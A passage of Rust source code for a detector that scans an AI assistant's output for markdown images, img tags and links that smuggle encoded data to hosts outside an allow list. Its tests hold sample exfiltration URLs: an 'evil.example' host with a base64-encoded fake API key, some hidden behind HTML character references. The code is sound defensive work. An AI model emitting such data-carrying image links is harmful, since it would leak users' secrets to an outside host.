                } else if c == b')' {
                    if depth == 0 {
                        break;
                    }
                    depth -= 1;
                }
                p += 1;
            }
        }
        if p > t.len() || p == us {
            return None;
        }
        if (p - us >= MAX_URL && p < t.len()) || (stream_open && p == t.len()) {
            return Some((us, p, p, true));
        }
        ue = p;
    }
    if let Some(&end) = tails.get(&p) {
        return end.map(|e| (us, ue, e, false));
    }
    let end = inline_tail(t, p, title_closers);
    tails.insert(p, end);
    end.map(|e| (us, ue, e, false))
}

/// The end (after `)`) of an inline image or link whose destination ends at `p`: optional whitespace, an
/// optional title, optional whitespace, then `)`. A title longer than `MAX_TITLE` ends the image at the cut.
/// It depends only on `p`, so a scan works it out once per position.
fn inline_tail(t: &[u8], mut p: usize, title_closers: &mut Option<TitleClosers>) -> Option<usize> {
    let from = p;
    while p < t.len() && is_ws(t[p]) {
        p += 1;
    }
    work(p - from);
    if let Some(&q) = t.get(p) {
        if q == b'"' || q == b'\'' || q == b'(' {
            let close = if q == b'(' { b')' } else { q };
            let limit = t.len().min(p + 1 + MAX_TITLE);
            let tc = title_closers.get_or_insert_with(|| TitleClosers::build(t));
            match tc.next_closer(close, p + 1, limit) {
                Some(c) => {
                    p = c + 1;
                    let ws_from = p;
                    while p < t.len() && is_ws(t[p]) {
                        p += 1;
                    }
                    work(p - ws_from);
                }
                None if limit < t.len() => return Some(limit),
                None => return None,
            }
        }
    }
    if t.get(p) == Some(&b')') {
        Some(p + 1)
    } else {
        None
    }
}

/// HTML tokenizer states inside a start tag (WHATWG 13.2.5), as far as they decide where the tag ends.
#[derive(Clone, Copy)]
enum TagState {
    /// The tag name.
    Name,
    /// Before an attribute name (also after a quoted value and after `/`).
    BeforeAttr,
    /// An attribute name: `=` here starts its value; quotes are ordinary.
    Attr,
    /// Whitespace after an attribute name.
    AfterAttr,
    /// After `=`, before the value: only here does a quote open a quoted value.
    BeforeValue,
    /// A value in double or in single quotes.
    DoubleQuoted,
    SingleQuoted,
    /// An unquoted value: runs to whitespace or `>`; quotes and `=` are ordinary.
    Unquoted,
}

impl TagState {
    /// Every state, in the order of its discriminant.
    const ALL: [Self; 8] = [
        Self::Name,
        Self::BeforeAttr,
        Self::Attr,
        Self::AfterAttr,
        Self::BeforeValue,
        Self::DoubleQuoted,
        Self::SingleQuoted,
        Self::Unquoted,
    ];

    /// The state after `c`, or `None` when `c` ends the tag. As in the HTML tokenizer, a quote opens a value only
    /// right after an attribute name's `=` (and optional whitespace); in a tag or attribute name, an unquoted
    /// value, or a leading `=`, it is an ordinary character.
    fn step(self, c: u8) -> Option<Self> {
        let quoted = matches!(self, Self::DoubleQuoted | Self::SingleQuoted);
        if c == b'>' && !quoted {
            return None;
        }
        Some(match self {
            Self::Name | Self::BeforeAttr if is_html_ws(c) || c == b'/' => Self::BeforeAttr,
            Self::Name => Self::Name,
            // A `=` here starts an attribute name.
            Self::BeforeAttr => Self::Attr,
            Self::Attr if is_html_ws(c) => Self::AfterAttr,
            Self::Attr if c == b'/' => Self::BeforeAttr,
            Self::Attr | Self::AfterAttr if c == b'=' => Self::BeforeValue,
            Self::Attr => Self::Attr,
            Self::AfterAttr if is_html_ws(c) => Self::AfterAttr,
            Self::AfterAttr if c == b'/' => Self::BeforeAttr,
            Self::AfterAttr => Self::Attr,
            Self::BeforeValue if is_html_ws(c) => Self::BeforeValue,
            Self::BeforeValue if c == b'"' => Self::DoubleQuoted,
            Self::BeforeValue if c == b'\'' => Self::SingleQuoted,
            Self::BeforeValue => Self::Unquoted,
            Self::DoubleQuoted if c == b'"' => Self::BeforeAttr,
            Self::SingleQuoted if c == b'\'' => Self::BeforeAttr,
            Self::DoubleQuoted | Self::SingleQuoted => self,
            Self::Unquoted if is_html_ws(c) => Self::BeforeAttr,
            Self::Unquoted => Self::Unquoted,
        })
    }
}

/// CommonMark's grammar of a start tag (6.6), which is stricter than the HTML tokenizer: whitespace separates
/// attributes, and names and unquoted values hold no quotes. What it rejects is text in a paragraph.
#[derive(Clone, Copy)]
enum Grammar {
    /// The tag name.
    Name,
    /// Whitespace, where an attribute may start.
    Space,
    /// An attribute name, and whitespace after one.
    Attr,
    AfterAttr,
    /// After `=`, before the value.
    BeforeValue,
    /// A value in double quotes, in single quotes, and without quotes.
    DoubleQuoted,
    SingleQuoted,
    Unquoted,
    /// After a quoted value.
    AfterValue,
    /// After the `/` of `/>`.
    Slash,
    /// After the `>`: accepted.
    Done,
}

impl Grammar {
    /// Whether CommonMark accepts `tag` (from its `<` to its `>`).
    fn accepts(tag: &[u8]) -> bool {
        work(tag.len());
        let state = tag
            .iter()
            .skip(1)
            .try_fold(Self::Name, |state, &c| state.step(c));
        matches!(state, Some(Self::Done))
    }

    /// The state after `c`, or `None` when no tag has `c` there.
    fn step(self, c: u8) -> Option<Self> {
        let ws = is_html_ws(c);
        let starts_name = c.is_ascii_alphabetic() || matches!(c, b'_' | b':');
        let in_name = starts_name || c.is_ascii_digit() || matches!(c, b'.' | b'-');
        let bare = !ws && !matches!(c, b'"' | b'\'' | b'=' | b'<' | b'>' | b'`');
        Some(match self {
            Self::Done => return None,
            Self::DoubleQuoted if c == b'"' => Self::AfterValue,
            Self::SingleQuoted if c == b'\'' => Self::AfterValue,
            Self::DoubleQuoted | Self::SingleQuoted => self,
            Self::BeforeValue if ws => Self::BeforeValue,
            Self::BeforeValue if c == b'"' => Self::DoubleQuoted,
            Self::BeforeValue if c == b'\'' => Self::SingleQuoted,
            Self::BeforeValue | Self::Unquoted if bare => Self::Unquoted,
            Self::BeforeValue => return None,
            _ if c == b'>' => Self::Done,
            Self::Slash => return None,
            Self::Name if c.is_ascii_alphanumeric() || c == b'-' => Self::Name,
            Self::Attr if in_name => Self::Attr,
            Self::Space | Self::AfterAttr if starts_name => Self::Attr,
            Self::Attr | Self::AfterAttr if c == b'=' => Self::BeforeValue,
            Self::Attr | Self::AfterAttr if ws => Self::AfterAttr,
            _ if ws => Self::Space,
            _ if c == b'/' => Self::Slash,
            _ => return None,
        })
    }
}

/// What follows a position in a tag, given the tokenizer state there.
#[derive(Clone, Copy)]
struct Rest {
    /// The end of the tag.
    end: usize,
    /// The value of the current attribute, if it has one. Inside the value only its end is known.
    value: Option<Value>,
    /// The first `src` and `srcset` values of the attributes after the current one.
    src: Option<Value>,
    srcset: Option<Value>,
}

impl Rest {
    /// What follows byte `k`, in state `from` before it and in state `to` after it, when `self` follows the
    /// next byte.
    fn before(mut self, t: &[u8], k: usize, from: TagState, to: TagState) -> Self {
        use TagState::{
            AfterAttr, Attr, BeforeAttr, BeforeValue, DoubleQuoted, SingleQuoted, Unquoted,
        };
        match (from, to) {
            // An attribute name starts here.
            (BeforeAttr | AfterAttr, Attr) => {
                let value = self.value.take();
                if value.is_some() && attr_named(t, k, b"src") {
                    self.src = value;
                } else if value.is_some() && attr_named(t, k, b"srcset") {
                    self.srcset = value;
                }
            }
            (BeforeValue, DoubleQuoted | SingleQuoted) => {
                self.value = self.value.map(|v| Value {
                    start: k + 1,
                    quoted: true,
                    ..v
                });
            }
            (BeforeValue, Unquoted) => self.value = self.value.map(|v| Value { start: k, ..v }),
            // The value ends here.
            (DoubleQuoted | SingleQuoted | Unquoted, BeforeAttr) => self.value = Some(ends_at(k)),
            _ => {}
        }
        self
    }
}

/// A value that ends at `k`, before its start is known.
fn ends_at(k: usize) -> Value {
    Value {
        start: k,
        end: k,
        quoted: false,
    }
}

/// Whether the attribute name that starts at `k` is `name`.
fn attr_named(t: &[u8], k: usize, name: &[u8]) -> bool {
    let after = k + name.len();
    t.get(k..after)
        .is_some_and(|n| n.eq_ignore_ascii_case(name))
        && t.get(after)
            .is_some_and(|&b| is_html_ws(b) || matches!(b, b'=' | b'/' | b'>'))
}

/// Every img tag that closes, in order. One pass from the end of the text, keeping what follows for a tag in each
/// state at the current position, so tags that never close, overlap, or all run to the same `>` do not each walk
/// the text.
fn close_tags(t: &[u8]) -> Vec<Tag> {
    let mut tags = Vec::new();
    let Some(first) = memchr::memchr_iter(b'<', t).find(|&i| img_name(t, i).is_some()) else {
        return tags;
    };
    // What follows byte `k` for a tag that is in each state right after it, if the tag closes.
    let mut rests: [Option<Rest>; TagState::ALL.len()] = [None; TagState::ALL.len()];
    for k in (first..t.len()).rev() {
        work(1);
        let c = t[k];
        if c == b'<' && img_name(t, k).is_some() {
            if let Some(rest) = rests[TagState::Name as usize] {
                tags.push(Tag {
                    start: k,
                    end: rest.end,
                    src: rest.src,
                    srcset: rest.srcset,
                });
            }
        }
        rests = TagState::ALL.map(|st| match st.step(c) {
            Some(next) => rests[next as usize].map(|rest| rest.before(t, k, st, next)),
            None => Some(Rest {
                end: k + 1,
                value: matches!(st, TagState::Unquoted).then(|| ends_at(k)),
                src: None,
                srcset: None,
            }),
        });
    }
    tags.reverse();
    tags
}

/// The URL of each candidate in a `srcset` value: candidates are separated by commas, and each is a URL (a
/// run of non-whitespace; trailing commas end the candidate) followed by optional descriptors.
fn srcset_urls(v: &str, urls: &mut Vec<String>) {
    let mut rest = v;
    loop {
        rest = rest.trim_start_matches(|c: char| c.is_ascii_whitespace() || c == ',');
        if rest.is_empty() {
            return;
        }
        let n = rest
            .find(|c: char| c.is_ascii_whitespace())
            .unwrap_or(rest.len());
        let (url, after) = rest.split_at(n);
        let bare = url.trim_end_matches(',');
        urls.push(String::from(bare));
        rest = if bare.len() < url.len() {
            after
        } else {
            // Descriptors run to the next comma.
            after.find(',').map_or("", |k| &after[k + 1..])
        };
    }
}

/// A reference label normalised as CommonMark matches labels: Unicode case fold, whitespace collapsed.
fn norm_label(l: &[u8]) -> String {
    let s = String::from_utf8_lossy(l);
    s.split_whitespace()
        .map(case_fold)
        .collect::<Vec<_>>()
        .join(" ")
}

/// Full Unicode case fold, per character: lowercase, then uppercase and lowercase again, so the forms the
/// fold merges but lowercasing keeps apart (`ß`/`ẞ` and `ss`, final `ς` and `σ`, `ſ` and `s`, ligatures)
/// meet. Dotless `ı`, which the fold keeps apart from `i`, is kept as it is.
fn case_fold(w: &str) -> String {
    let mut out = String::with_capacity(w.len());
    for c in w.chars() {
        if c == '\u{131}' {
            out.push(c);
            continue;
        }
        for l in c.to_lowercase() {
            for u in l.to_uppercase() {
                out.extend(u.to_lowercase());
            }
        }
    }
    out
}

/// Where a reference definition may start in `line`: after indentation and any blockquote (`>`) or list item
/// (`-`, `+`, `*`, `1.`, `1)`) markers, since a definition may sit inside either container.
fn def_start(line: &[u8]) -> usize {
    let mut p = 0;
    loop {
        while p < line.len() && (line[p] == b' ' || line[p] == b'\t') {
            p += 1;
        }
        let spaced = |k: usize| matches!(line.get(k), Some(b' ' | b'\t'));
        match line.get(p) {
            Some(b'>') => p += 1,
            Some(b'-' | b'+' | b'*') if spaced(p + 1) => p += 2,
            Some(b'0'..=b'9') => {
                let n = line[p..]
                    .iter()
                    .take(10)
                    .take_while(|b| b.is_ascii_digit())
                    .count();
                if n <= 9 && matches!(line.get(p + n), Some(b'.' | b')')) && spaced(p + n + 1) {
                    p += n + 2;
                } else {
                    return p;
                }
            }
            _ => return p,
        }
    }
}

/// Where a definition's continuation line starts: after indentation and any blockquote markers.
fn continuation_start(line: &[u8]) -> usize {
    let mut p = 0;
    while p < line.len() && matches!(line[p], b' ' | b'\t' | b'>') {
        p += 1;
    }
    p
}

/// The label of the definition whose `[` is at `open` in line `at`: its text, the line it ends on and the offset
/// after its `]`. A label may run over line endings but not a blank line, holds no unescaped `[`, and is at most
/// `MAX_LABEL` bytes. A walk stops at the next unescaped `[`, so walks from different starts do not overlap.
fn def_label(lines: &[&[u8]], mut at: usize, open: usize) -> Option<(Vec<u8>, usize, usize)> {
    let mut label = Vec::new();
    let mut from = open + 1;
    loop {
        let line = lines[at];
        let mut k = from;
        while k < line.len() && label.len() + (k - from) <= MAX_LABEL {
            match line[k] {
                b'\\' => k += 1,
                b'[' => return None,
                b']' => {
                    label.extend_from_slice(&line[from..k]);
                    return Some((label, at, k + 1));
                }
                _ => {}
            }
            work(1);
            k += 1;
        }
        label.extend_from_slice(&line[from..k.min(line.len())]);
        label.push(b' ');
        if label.len() > MAX_LABEL {
            return None;
        }
        at += 1;
        let next = lines.get(at)?;
        from = continuation_start(next);
        if next[from..].is_empty() {
            return None;
        }
    }
}

/// Reference definitions (`[label]: url`) in the text: normalised label, URL, truncated. The label may span lines
/// and the URL may start on the next line (CommonMark allows one line ending after the `:`). A URL longer than
/// `MAX_URL` is cut there and marked truncated, as inline destinations are. A label defined more than once is
/// returned each time.
fn definitions(t: &[u8]) -> Vec<(String, String, bool, usize, usize)> {
    let mut defs = Vec::new();
    if memchr::memmem::find(t, b"]:").is_none() {
        return defs;
    }
    let mut lines: Vec<&[u8]> = Vec::new();
    let mut line_starts: Vec<usize> = Vec::new();
    let mut from = 0;
    while from < t.len() {
        let (end, next) = line_end(t, from);
        lines.push(&t[from..end]);
        line_starts.push(from);
        from = next;
    }
    // Every line is looked at, also those an earlier label ran over.
    for (at, line) in lines.iter().enumerate() {
        let p = def_start(line);
        if line.get(p) != Some(&b'[') {
            continue;
        }
        let Some((label, last, after)) = def_label(&lines, at, p) else {
            continue;
        };
        if lines[last].get(after) != Some(&b':') {
            continue;
        }
        let mut rest = &lines[last][after + 1..];
        let mut rest_base = line_starts[last] + after + 1;
        let mut q = 0;
        while q < rest.len() && is_ws(rest[q]) {
            q += 1;
        }
        if q == rest.len() {
            let Some(next) = lines.get(last + 1) else {
                continue;
            };
            rest = next;
            rest_base = line_starts[last + 1];
            q = continuation_start(rest);
        }
        let (us, ue, raw_end);
        if rest.get(q) == Some(&b'<') {
            us = q + 1;
            ue = angle_stop(rest, us, rest.len());
            if rest.get(ue) != Some(&b'>') {
                continue;
            }
            raw_end = rest_base + ue + 1;
        } else {
            us = q;
            let mut k = q;
            while k < rest.len() && !is_ws(rest[k]) {
                k += 1;
            }
            ue = k;
            raw_end = rest_base + ue;
        }
        if ue > us {
            // An invalid byte is read as U+FFFD, as in inline destinations.
            let url = String::from_utf8_lossy(&rest[us..ue.min(us + MAX_URL)]);
            let raw_start = line_starts[at] + p;
            defs.push((
                norm_label(&label),
                url.into_owned(),
                ue - us > MAX_URL,
                raw_start,
                raw_end,
            ));
        }
    }
    defs
}

fn shannon(b: &[u8]) -> f32 {
    if b.is_empty() {
        return 0.0;
    }
    let mut counts = [0u32; 256];
    for &c in b {
        counts[c as usize] += 1;
    }
    let n = b.len() as f32;
    counts
        .iter()
        .filter(|&&c| c > 0)
        .map(|&c| {
            let p = c as f32 / n;
            -p * p.log2()
        })
        .sum()
}

/// A base64-, base64url- or hex-looking token of at least `min` characters.
fn datalike(s: &str, min: usize) -> bool {
    // Padding, and a backslash that stood before the whitespace ending a markdown destination.
    let s = s.trim_end_matches(['=', '\\']);
    let b = s.as_bytes();
    if b.len() < min {
        return false;
    }
    let (mut up, mut lo, mut dg) = (false, false, false);
    let mut dashes = 0usize;
    for &c in b {
        match c {
            b'A'..=b'Z' => up = true,
            b'a'..=b'z' => lo = true,
            b'0'..=b'9' => dg = true,
            b'-' => dashes += 1,
            b'+' | b'/' | b'_' => {}
            _ => return false,
        }
    }
    if b.len() >= 32 && b.iter().all(u8::is_ascii_hexdigit) {
        return true;
    }
    up && lo && dg && dashes * 6 <= b.len() && shannon(b) >= 3.5
}

fn value_suspicious(v: &str) -> bool {
    v.len() >= 64 || datalike(v, 24) || (v.len() >= 32 && v.contains(' '))
}

/// Decode what a renderer decodes in a URL before fetching it: HTML character references (`&#58;`, `&#x3a;`,
/// `&amp;`, `&colon;`…) and, in a markdown destination, backslash escapes of ASCII punctuation (`\.` is `.`).
/// In an HTML attribute value a numeric reference needs no `;`. Borrowed when there is nothing to decode.
fn decode_refs(s: &str, syntax: Syntax) -> Cow<'_, str> {
    let escapes = syntax == Syntax::Markdown;
    let special = |b: u8| b == b'&' || (escapes && b == b'\\');
    let first = if escapes {
        memchr::memchr2(b'&', b'\\', s.as_bytes())
    } else {
        memchr::memchr(b'&', s.as_bytes())
    };
    let Some(first) = first else {
        return Cow::Borrowed(s);
    };
    let html = syntax == Syntax::Html;
    let mut out = String::with_capacity(s.len());
    out.push_str(&s[..first]);
    let mut rest = &s[first..];
    while let Some(p) = rest.bytes().position(special) {
        out.push_str(&rest[..p]);
        rest = &rest[p..];
        if rest.as_bytes()[0] == b'\\' {
            match rest.as_bytes().get(1) {
                Some(&c) if c.is_ascii_punctuation() => {
                    out.push(char::from(c));
                    rest = &rest[2..];
                }
                // Before anything else a backslash is literal.
                _ => {
                    out.push('\\');
                    rest = &rest[1..];
                }
            }
            continue;
        }
        match char_ref(rest, html) {
            Some((c, n)) => {
                out.push(c);
                rest = &rest[n..];
            }
            None => {
                out.push('&');
                rest = &rest[1..];
            }
        }
    }
    out.push_str(rest);
    Cow::Owned(out)
}

/// The character a `;`-terminated reference at the start of `s` (which starts with `&`) stands for, and the
/// reference's length. Named references cover those that can spell or hide URL syntax. With `html`, a numeric
/// reference may also end at its first non-digit, as the HTML tokenizer reads attribute values.
fn char_ref(s: &str, html: bool) -> Option<(char, usize)> {
    if html {
        if let Some(r) = s.strip_prefix("&#") {
            let (hex, digits) = match r.strip_prefix(['x', 'X']) {
                Some(h) => (true, h),
                None => (false, r),
            };
            let n = digits
                .bytes()
                .take_while(|b| {
                    if hex {
                        b.is_ascii_hexdigit()
                    } else {
                        b.is_ascii_digit()
                    }
                })
                .count();
            if n == 0 {
                return None;
            }
            let v = u32::from_str_radix(&digits[..n], if hex { 16 } else { 10 }).ok()?;
            let c = char::from_u32(v)?;
            let semi = usize::from(digits.as_bytes().get(n) == Some(&b';'));
            return Some((c, s.len() - digits.len() + n + semi));
        }
    }
    let semi = s.bytes().take(34).position(|b| b == b';')?;
    let body = &s[1..semi];
    let c = if let Some(num) = body.strip_prefix('#') {
        // Digits only: `from_str_radix` and `parse` would also take a leading `+`, which no renderer reads.
        let v = match num.strip_prefix(['x', 'X']) {
            Some(h) if h.bytes().all(|b| b.is_ascii_hexdigit()) => {
                u32::from_str_radix(h, 16).ok()?
            }
            None if num.bytes().all(|b| b.is_ascii_digit()) => num.parse::<u32>().ok()?,
            _ => return None,
        };
        char::from_u32(v)?
    } else {
        // Every HTML named reference for a tab, a line feed or ASCII punctuation: the URL parser strips tabs
        // and line feeds, and an undecoded `&...;` would read as a parameter separator.
        match body {
            "Tab" => '\t',
            "NewLine" => '\n',
            "excl" => '!',
            "quot" | "QUOT" => '"',
            "num" => '#',
            "dollar" => '$',
            "percnt" => '%',
            "amp" | "AMP" => '&',
            "apos" => '\'',
            "lpar" => '(',
            "rpar" => ')',
            "ast" | "midast" => '*',
            "plus" => '+',
            "comma" => ',',
            "period" => '.',
            "sol" => '/',
            "colon" => ':',
            "semi" => ';',
            "lt" | "LT" => '<',
            "equals" => '=',
            "gt" | "GT" => '>',
            "quest" => '?',
            "commat" => '@',
            "lsqb" | "lbrack" => '[',
            "bsol" => '\\',
            "rsqb" | "rbrack" => ']',
            "Hat" => '^',
            "lowbar" | "UnderBar" => '_',
            "grave" | "DiacriticalGrave" => '`',
            "lcub" | "lbrace" => '{',
            "verbar" | "vert" | "VerticalLine" => '|',
            "rcub" | "rbrace" => '}',
            _ => return None,
        }
    };
    Some((c, semi + 1))
}

/// The bytes of URL `s` as the URL parser reads them: surrounding whitespace and leading C0 controls trimmed,
/// tabs and line breaks removed.
fn url_bytes(s: &str) -> Vec<u8> {
    s.trim()
        .trim_start_matches(|c: char| c <= ' ')
        .bytes()
        .filter(|&b| !matches!(b, b'\t' | b'\n' | b'\r'))
        .collect()
}

/// Whether the authority of URL `s` (after its scheme, if any, and the slashes that follow) ends in `s`: a
/// `/`, `\`, `?` or `#` follows it.
fn authority_ends(s: &str) -> bool {
    let b = url_bytes(s);
    let scheme = b.iter().position(|&c| c == b':').filter(|&i| {
        i > 0
            && b[0].is_ascii_alphabetic()
            && b[1..i]
                .iter()
                .all(|&c| c.is_ascii_alphanumeric() || matches!(c, b'+' | b'-' | b'.'))
    });
    let mut rest = &b[scheme.map_or(0, |i| i + 1)..];
    while let [b'/' | b'\\', tail @ ..] = rest {
        rest = tail;
    }
    rest.iter()
        .any(|&c| matches!(c, b'/' | b'\\' | b'?' | b'#'))
}

/// Drop an incomplete trailing character reference (or odd trailing backslash in markdown) caused by
/// slicing a cut URL at `CUT_HEAD` bytes.
fn strip_cut_tail(head: &str, syntax: Syntax) -> &str {
    let mut s = head;
    if syntax == Syntax::Markdown {
        let trailing_bs = s.bytes().rev().take_while(|&b| b == b'\\').count();
        if trailing_bs & 1 == 1 {
            s = &s[..s.len() - 1];
        }
    }
    let start = s.len().saturating_sub(34);
    if let Some(rel) = s.as_bytes()[start..].iter().rposition(|&b| b == b'&') {
        let amp = start + rel;
        let tail = &s[amp + 1..];
        let incomplete = if let Some(num) = tail.strip_prefix('#') {
            if let Some(hex) = num.strip_prefix(['x', 'X']) {
                hex.bytes().all(|b| b.is_ascii_hexdigit())
            } else {
                num.bytes().all(|b| b.is_ascii_digit())
            }
        } else {
            tail.bytes().all(|b| b.is_ascii_alphabetic())
        };
        if incomplete {
            return &s[..amp];
        }
    }
    s
}

/// Whether URL `s` has an http or https scheme, or is scheme-relative (read as https).
fn http_like(s: &str) -> bool {
    let b = url_bytes(s);
    let lead = |p: &[u8]| b.get(..p.len()).is_some_and(|h| h.eq_ignore_ascii_case(p));
    matches!(b.as_slice(), [b'/' | b'\\', b'/' | b'\\', ..])
        || lead(&b"http:"[..])
        || lead(&b"https:"[..])
}

/// Whether a truncated URL prefix `s` is already `http_like` OR could still become an http(s) /
/// scheme-relative URL after the `CUT_HEAD` cut (for example when leading or embedded whitespace/control
/// character references pad out the head).
fn http_like_or_prefix(s: &str) -> bool {
    let b = url_bytes(s);
    if b.is_empty() {
        return true;
    }
    let prefix_or_lead = |p: &[u8]| {
        let n = b.len().min(p.len());
        b[..n].eq_ignore_ascii_case(&p[..n])
    };
    matches!(
        b.as_slice(),
        [b'/' | b'\\'] | [b'/' | b'\\', b'/' | b'\\', ..]
    ) || prefix_or_lead(&b"http:"[..])
        || prefix_or_lead(&b"https:"[..])
}

/// `s` with its percent escapes decoded, an invalid byte read as U+FFFD.
fn percent_decoded(s: &str) -> String {
    let b = s.as_bytes();
    let digit = |k: usize| b.get(k).and_then(|&c| char::from(c).to_digit(16));
    let mut out = Vec::with_capacity(b.len());
    let mut k = 0;
    while k < b.len() {
        match (b[k], digit(k + 1), digit(k + 2)) {
            (b'%', Some(h), Some(l)) => {
                out.push((h * 16 + l) as u8);
                k += 3;
            }
            (c, _, _) => {
                out.push(c);
                k += 1;
            }
        }
    }
    String::from_utf8_lossy(&out).into_owned()
}

/// Whether the URL is an absolute http(s) URL that carries data, and its host is not allowed. A `truncated`
/// URL (longer than this module reads) carries data by its length alone.
fn suspicious(raw: &str, allow: &[String], truncated: bool) -> bool {
    // Leading C0 controls and spaces go first, as the URL parser drops them before it reads the scheme.
    let raw = raw.trim().trim_start_matches(|c: char| c <= ' ');
    // Scheme-relative: two slashes or backslashes (a browser reads `\` as `/` in an http(s) URL), with any
    // tab or line break between them removed, as the URL parser does.
    let mut lead = raw.bytes().filter(|&b| !matches!(b, b'\t' | b'\n' | b'\r'));
    let relative = matches!(
        (lead.next(), lead.next()),
        (Some(b'/' | b'\\'), Some(b'/' | b'\\'))
    );
    let owned;
    let s = if relative {
        owned = format!("https:{raw}");
        owned.as_str()
    } else {
        raw
    };
    let Ok(u) = Url::parse(s) else {
        return false;
    };
    if u.scheme() != "http" && u.scheme() != "https" {
        return false;
    }
    let Some(host) = u.host_str() else {
        return false;
    };
    let host = host.trim_end_matches('.').to_ascii_lowercase();
    if allow.iter().any(|a| {
        host == *a
            || (host.len() > a.len()
                && host.ends_with(a.as_str())
                && host.as_bytes()[host.len() - a.len() - 1] == b'.')
    }) {
        return false;
    }
    if truncated {
        return true;
    }
    if let Some(url::Host::Domain(d)) = u.host() {
        if d.split('.').any(|l| l.len() >= 40 || datalike(l, 32)) {
            return true;
        }
    }
    // A client that fetches the URL sends its user information along.
    if [u.username(), u.password().unwrap_or_default()]
        .iter()
        .any(|s| value_suspicious(&percent_decoded(s)))
    {
        return true;
    }
    let mut n = 0usize;
    for (k, v) in u.query_pairs() {
        n += 1;
        if value_suspicious(&v) || value_suspicious(&k) || datalike(&k, 24) {
            return true;
        }
    }
    if n >= MAX_PARAMS || u.query().map_or(0, str::len) >= MAX_QUERY {
        return true;
    }
    // The server and any script on the page decode these as they decode a parameter (`%3D%3D` is `==`).
    if let Some(f) = u.fragment() {
        if f.len() >= 48 || datalike(&percent_decoded(f), 24) {
            return true;
        }
    }
    if let Some(segs) = u.path_segments() {
        for seg in segs {
            let seg = percent_decoded(seg);
            let core = match seg.rfind('.') {
                Some(p) if seg.len() - p <= 6 => &seg[..p],
                _ => &seg[..],
            };
            if datalike(core, 32) {
                return true;
            }
        }
    }
    false
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::types::{Direction, SpanKind};

    const DATA: &str = "https://evil.example/p.png?d=c2VjcmV0LWFwaS1rZXktMTIzNDU2Nzg5MC1hYmNkZWY";

    fn run(allow: &[&str], text: &[u8]) -> Vec<(String, usize, usize)> {
        let inst = Instance {
            allow: allow.iter().map(|s| (*s).to_owned()).collect(),
        };
        let cx = ScanCx {
            kind: SpanKind::Assistant,
            direction: Direction::Output,
            path: "/",
            history: false,
            meta: false,
            decoded: text,
            continued: false,
            open: false,
        };
        let mut out = Vec::new();
        inst.scan(text, &cx, &mut out);
        out.into_iter()
            .map(|f| (f.variant, f.start, f.end))
            .collect()
    }

    #[test]
    fn r1_invalid_utf8_elsewhere_does_not_hide_an_image() {
        let img = format!("![x]({DATA})");
        let mut t = b"bad \xff byte ".to_vec();
        let at = t.len();
        t.extend_from_slice(img.as_bytes());
        t.extend_from_slice(b" cut \xe2\x82");
        assert_eq!(run(&[], &t), vec![("image".to_owned(), at, at + img.len())]);
    }

    #[test]
    fn r1_long_alt_text_does_not_hide_an_image() {
        let img = format!("![{}]({DATA})", "a".repeat(400));
        let f = run(&[], img.as_bytes());
        assert_eq!(f, vec![("image".to_owned(), 0, img.len())]);
    }

    #[test]
    fn r1_overlong_destination_is_reported_not_skipped() {
        let img = format!("![x](https://evil.example/{})", "a".repeat(MAX_URL + 100));
        let f = run(&[], img.as_bytes());
        assert_eq!(f.len(), 1);
        assert_eq!((f[0].0.as_str(), f[0].1), ("image", 0));
        // An allowed host stays allowed even when cut.
        assert!(run(&["evil.example"], img.as_bytes()).is_empty());
    }

    #[test]
    fn r1_overlong_title_does_not_hide_an_image() {
        let img = format!("![x]({DATA} \"{}\")", "t".repeat(MAX_TITLE + 10));
        let f = run(&[], img.as_bytes());
        assert_eq!(f.len(), 1);
        assert_eq!((f[0].0.as_str(), f[0].1), ("image", 0));
    }

    #[test]
    fn r1_long_img_tag_and_autolink_are_read() {
        let tag = format!("<img alt=\"{}\" src=\"{DATA}\">", "a".repeat(5000));
        assert_eq!(
            run(&[], tag.as_bytes()),
            vec![("html_img".to_owned(), 0, tag.len())]
        );
        let link = format!("<{DATA}&z={}>", "b".repeat(5000));
        assert_eq!(
            run(&[], link.as_bytes()),
            vec![("link".to_owned(), 0, link.len())]
        );
    }

    #[test]
    fn r1_apostrophe_in_unquoted_value_does_not_hide_an_img_tag() {
        let tag = format!("<img src=\"{DATA}\" alt=it's>");
        let t = format!("{tag} and more text");
        assert_eq!(
            run(&[], t.as_bytes()),
            vec![("html_img".to_owned(), 0, tag.len())]
        );
    }

    #[test]
    fn r1_character_references_are_decoded() {
        let tag =
            "<img src=\"https&#58;//evil.example/p.png?d=c2VjcmV0LWFwaS1rZXktMTIzNDU2Nzg5MC1hYmNkZWY\">";
        assert_eq!(
            run(&[], tag.as_bytes()),
            vec![("html_img".to_owned(), 0, tag.len())]
        );
        let img = "![x](&#104;ttps&colon;//evil.example/p.png?d=c2VjcmV0LWFwaS1rZXktMTIzNDU2Nzg5MC1hYmNkZWY)";
        assert_eq!(
            run(&[], img.as_bytes()),
            vec![("image".to_owned(), 0, img.len())]
        );
        assert_eq!(
            decode_refs("a&amp;b&#x3A;&bogus;&", Syntax::Markdown),
            "a&b:&bogus;&"
        );
    }

    #[test]
    fn r1_allow_hosts_are_idna_normalised() {
        let p = serde_json::json!({"allow_hosts": ["Bücher.de.", "*.cdn.example"]});
        let allow = parse_allow("g", &p).unwrap();
        assert_eq!(allow, vec!["xn--bcher-kva.de", "cdn.example"]);
        let img = "![x](https://bücher.de/p.png?d=c2VjcmV0LWFwaS1rZXktMTIzNDU2Nzg5MC1hYmNkZWY)";
        let refs: Vec<&str> = allow.iter().map(String::as_str).collect();
        assert!(run(&refs, img.as_bytes()).is_empty());
        assert!(parse_allow("g", &serde_json::json!({"allow_hosts": ["a?b"]})).is_err());
    }

    const B64: &str = "c2VjcmV0LWFwaS1rZXktMTIzNDU2Nzg5MC1hYmNkZWY";

    #[test]
    fn r1rev_quote_inside_an_unquoted_value_or_name_does_not_hide_img_tags() {
        // A quote inside an unquoted value is an ordinary character: the tag ends at `>`, and the next
        // tag is still read.
        let first = format!("<img src=https://evil.example/p.png?d='{B64}{B64}>");
        let second = format!("<img src=\"{DATA}\">");
        let t = format!("{first} text {second}");
        assert_eq!(
            run(&[], t.as_bytes()),
            vec![
                ("html_img".to_owned(), 0, first.len()),
                ("html_img".to_owned(), first.len() + 6, t.len()),
            ]
        );
        // A quote after a second `=` in an unquoted value, or in an attribute name that starts with `=`.
        for tag in [
            format!("<img alt=a=\" src={DATA}>"),
            format!("<img =' src={DATA}>"),
        ] {
            assert_eq!(
                run(&[], tag.as_bytes()),
                vec![("html_img".to_owned(), 0, tag.len())],
                "{tag}"
            );
        }
    }

    #[test]
